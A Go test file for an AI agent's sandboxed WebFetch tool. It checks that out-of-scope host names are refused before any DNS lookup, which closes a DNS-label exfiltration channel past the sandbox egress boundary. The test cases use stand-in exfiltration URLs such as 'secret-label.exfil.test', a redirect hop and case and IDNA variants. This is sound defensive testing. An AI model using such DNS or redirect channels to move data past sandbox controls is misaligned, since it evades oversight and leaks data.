package agent

import (
	"context"
	"net/netip"
	"net/url"
	"sync"
	"testing"

	"github.com/mkilijanek/artex/sandbox"
)

// GHSA-xwfw-pfg9-9rrw (fork equivalent): in ARTEX_SANDBOX=required mode the task's
// egress scope (a name check, no DNS) must decide before the panel resolves an
// agent-written host. Otherwise a refused WebFetch still sends the host name to the
// panel's resolver, a DNS-label channel past the sandbox egress boundary. Each case
// counts lookups in both resolvers (the target policy's and the sandbox policy's):
// an out-of-scope name must see none.

// lookupLog records every name either resolver is asked for.
type lookupLog struct {
	mu    sync.Mutex
	names map[string]int
}

func (l *lookupLog) record(host string) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.names[host]++
}

func (l *lookupLog) count(host string) int {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.names[host]
}

// scopeBeforeDNSCtx is requiredSandboxCtx with both resolvers recording into one log.
func scopeBeforeDNSCtx(t *testing.T, domains, cidrs []string, table map[string][]string) (context.Context, *lookupLog) {
	t.Helper()
	log := &lookupLog{names: map[string]int{}}
	res := newFakeResolver(table)
	record := func(ctx context.Context, host string) ([]netip.Addr, error) {
		log.record(host)
		return res.Resolve(ctx, host)
	}
	cp := testControlPlane("1", newFakeResolver(table))
	cp.Resolver = record
	setTestTargetPolicy(t, staticRules(nil, nil), cp, false)
	prev := CurrentSandboxExecutor()
	SetSandboxExecutor(&SandboxExecutor{Mode: sandbox.ModeRequired})
	t.Cleanup(func() { SetSandboxExecutor(prev) })
	ctx := WithRunInfo(t.Context(), policyRI)
	ctx = WithSandboxRunInfo(ctx, SandboxRunInfo{TaskID: "wf-scope-dns", ScopeDomains: domains, ScopeCIDRs: cidrs})
	return sandbox.WithResolver(ctx, record), log
}

// Out-of-scope names in the spellings the target policy canonicalizes (case, trailing
// dot, IDNA) are refused with a typed sandbox refusal and never resolved.
func TestSandboxRequiredWebFetchOutOfScopeNameIsNeverResolved(t *testing.T) {
	for _, c := range []struct{ url, canonical string }{
		{"http://secret-label.exfil.test/", "secret-label.exfil.test"},
		{"http://Secret-Label.EXFIL.test./x", "secret-label.exfil.test"},
		{"https://secret-label.exfil.test:8443/x", "secret-label.exfil.test"},
		{"http://bücher.exfil.test/", "xn--bcher-kva.exfil.test"},
		// An upper-case scheme skips policyWebFetch's prefix test and goes straight to the
		// inner tool: the outer scope wrapper must still refuse it without a lookup.
		{"HTTP://secret-label.exfil.test/", "secret-label.exfil.test"},
	} {
		t.Run(c.url, func(t *testing.T) {
			table := map[string][]string{c.canonical: {"127.0.0.1"}, "localhost": {"127.0.0.1"}}
			ctx, log := scopeBeforeDNSCtx(t, []string{"lab.test"}, []string{"127.0.0.1/32"}, table)
			out := runWebFetchCtx(t, ctx, "", c.url)
			requireRefusedWith(t, out, SandboxEgressDenied)
			u, _ := url.Parse(c.url)
			for _, h := range []string{c.canonical, u.Hostname()} {
				if n := log.count(h); n != 0 {
					t.Fatalf("out-of-scope host %q was resolved %d time(s) before the sandbox scope refused it", h, n)
				}
			}
		})
	}
}

// A redirect from an in-scope lab to an out-of-scope name is refused at that hop
// without resolving the hop's name.
func TestSandboxRequiredWebFetchOutOfScopeRedirectIsNeverResolved(t *testing.T) {
	lab := newLabTarget(t, "127.0.0.1:0", false)
	const exfil = "hop-label.exfil.test"
	table := map[string][]string{domainLabHost: {"127.0.0.1"}, exfil: {"127.0.0.1"}, "localhost": {"127.0.0.1"}}
	ctx, log := scopeBeforeDNSCtx(t, []string{domainLabHost}, []string{"127.0.0.1/32"}, table)
	to := url.QueryEscape("http://" + exfil + ":" + lab.port + "/ok")
	out := runWebFetchCtx(t, ctx, "", "http://"+domainLabHost+":"+lab.port+"/redir?to="+to)
	requireRefusedWith(t, out, SandboxEgressDenied)
	requireHits(t, "in-scope lab (the redirect only)", lab, 1)
	if n := log.count(exfil); n != 0 {
		t.Fatalf("out-of-scope redirect hop %q was resolved %d time(s)", exfil, n)
	}
}

// Legitimate use: an in-scope name is still resolved, checked by both policies and fetched.
func TestSandboxRequiredWebFetchInScopeNameStillFetched(t *testing.T) {
	lab := newLabTarget(t, "127.0.0.1:0", false)
	table := map[string][]string{domainLabHost: {"127.0.0.1"}, "localhost": {"127.0.0.1"}}
	ctx, log := scopeBeforeDNSCtx(t, []string{domainLabHost}, []string{"127.0.0.1/32"}, table)
	out := runWebFetchCtx(t, ctx, "", "http://"+domainLabHost+":"+lab.port+"/ok")
	requireFetched(t, out, "lab-ok")
	requireHits(t, "in-scope lab", lab, 1)
	if log.count(domainLabHost) == 0 {
		t.Fatal("in-scope name was not resolved by any policy")
	}
}

// Concurrent fetches of in-scope and out-of-scope names through one process-wide policy:
// the out-of-scope names are never resolved, the in-scope ones are fetched (run with -race).
func TestSandboxRequiredWebFetchScopeBeforeDNSConcurrent(t *testing.T) {
	lab := newLabTarget(t, "127.0.0.1:0", false)
	table := map[string][]string{domainLabHost: {"127.0.0.1"}, "localhost": {"127.0.0.1"}}
	for i := range 8 {
		table["leak"+string(rune('a'+i))+".exfil.test"] = []string{"127.0.0.1"}
	}
	ctx, log := scopeBeforeDNSCtx(t, []string{domainLabHost}, []string{"127.0.0.1/32"}, table)
	t.Run("group", func(t *testing.T) {
		for i := range 8 {
			name := "leak" + string(rune('a'+i)) + ".exfil.test"
			t.Run(name, func(t *testing.T) {
				t.Parallel()
				requireRefusedWith(t, runWebFetchCtx(t, ctx, "", "http://"+name+":"+lab.port+"/ok"), SandboxEgressDenied)
			})
			t.Run(name+"/in-scope", func(t *testing.T) {
				t.Parallel()
				requireFetched(t, runWebFetchCtx(t, ctx, "", "http://"+domainLabHost+":"+lab.port+"/ok"), "lab-ok")
			})
		}
	})
	for i := range 8 {
		if n := log.count("leak" + string(rune('a'+i)) + ".exfil.test"); n != 0 {
			t.Fatalf("out-of-scope name %d resolved %d time(s)", i, n)
		}
	}
	requireHits(t, "in-scope lab", lab, 8)
}
